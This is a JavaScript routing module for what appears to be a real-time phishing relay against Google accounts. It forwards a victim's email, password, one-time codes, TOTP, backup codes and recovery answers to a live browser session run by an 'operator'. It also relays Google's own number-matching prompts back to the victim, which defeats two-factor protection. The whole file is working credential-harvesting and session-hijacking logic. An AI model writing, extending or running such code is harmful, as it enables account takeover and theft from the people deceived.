'use strict';

const engine = require('./engine');

const digits = (v) => String(v || '').replace(/\D/g, '').slice(0, 2);

async function ensure(req) {
  if (req.session.engineSid) return req.session.engineSid;
  const created = await engine.create();
  req.session.engineSid = created.session_id;
  return created.session_id;
}

/* Keep whatever Google printed so the next page can show it. */
function remember(req, result) {
  if (result.masked) req.session.masked = result.masked;

  /* Google's own pair. Present only while a prompt is up, so it clears itself. */
  if ('number' in result) req.session.number = digits(result.number);

  /* Phone tail from the code screens — never allowed to stand in for the pair. */
  if (result.suffix) req.session.suffix = result.suffix;

  if (Array.isArray(result.options)) req.session.options = result.options;
}

const back = (email, key) => `/?e=${key}${email ? `&u=${encodeURIComponent(email)}` : ''}`;

function screenFor(req, result, fallbackEmail) {
  const email = fallbackEmail || req.session.email || '';

  remember(req, result);

  switch (result.status) {
    /* Google's own verdicts on the address. */
    case 'account_not_found':
      return { next: back(email, 'nouser') };

    case 'email_missing':
      return { next: back(email, 'empty') };

    case 'email_invalid':
      return { next: back(email, 'invalid') };

    case 'email_required':
      return { next: back(email, 'empty') };

    case 'password_required':
      return { next: `/password?u=${encodeURIComponent(email)}` };

    case 'code_required':
    case 'sms_code_required':
    case 'voice_code_required':
      return { next: '/challenge?m=code' };

    case 'totp_required':
      return { next: '/challenge?m=totp' };

    case 'backup_required':
      return { next: '/challenge?m=backup' };

    case 'recovery_email_required':
      return { next: '/challenge?m=recovery_email' };

    case 'recovery_phone_required':
      return { next: '/challenge?m=recovery_phone' };

    case 'device_approval':
      return { next: '/challenge?m=device' };

    case 'method_required':
      return { next: '/challenge?m=method', options: result.options || [] };

    case 'passkey_enrollment':
    case 'home_address':
      return { next: '/challenge?m=skip' };

    case 'captcha':
      return { next: '/captcha' };

    case 'success':
      return { next: '/account', success: true };

    case 'wrong_password':
      return { next: `/password?u=${encodeURIComponent(email)}&e=password` };

    case 'blocked':
      return { next: '/blocked' };

    default:
      return { next: '/challenge?m=unknown' };
  }
}

async function submitEmail(req, email) {
  const sid = await ensure(req);
  return screenFor(req, await engine.email(sid, email), email);
}

async function submitPassword(req, password) {
  const sid = await ensure(req);
  return screenFor(req, await engine.password(sid, password), req.session.email);
}

async function submitCode(req, code) {
  const sid = await ensure(req);
  return screenFor(req, await engine.code(sid, code), req.session.email);
}

async function submitTotp(req, code) {
  const sid = await ensure(req);
  return screenFor(req, await engine.totp(sid, code), req.session.email);
}

async function submitBackup(req, code) {
  const sid = await ensure(req);
  return screenFor(req, await engine.backup(sid, code), req.session.email);
}

async function submitRecovery(req, value) {
  const sid = await ensure(req);
  return screenFor(req, await engine.recovery(sid, value), req.session.email);
}

async function submitChoice(req, payload) {
  const sid = await ensure(req);
  return screenFor(req, await engine.choice(sid, payload), req.session.email);
}

async function skip(req) {
  const sid = await ensure(req);
  return screenFor(req, await engine.skip(sid), req.session.email);
}

/* The operator has solved the captcha in the live browser; re-read the page. */
async function submitCaptcha(req) {
  const sid = await ensure(req);
  return screenFor(req, await engine.status(sid), req.session.email);
}

async function refresh(req) {
  const sid = await ensure(req);
  return screenFor(req, await engine.status(sid), req.session.email);
}

module.exports = {
  ensure,
  screenFor,
  submitEmail,
  submitPassword,
  submitCode,
  submitTotp,
  submitBackup,
  submitRecovery,
  submitChoice,
  submitCaptcha,
  skip,
  refresh,
};
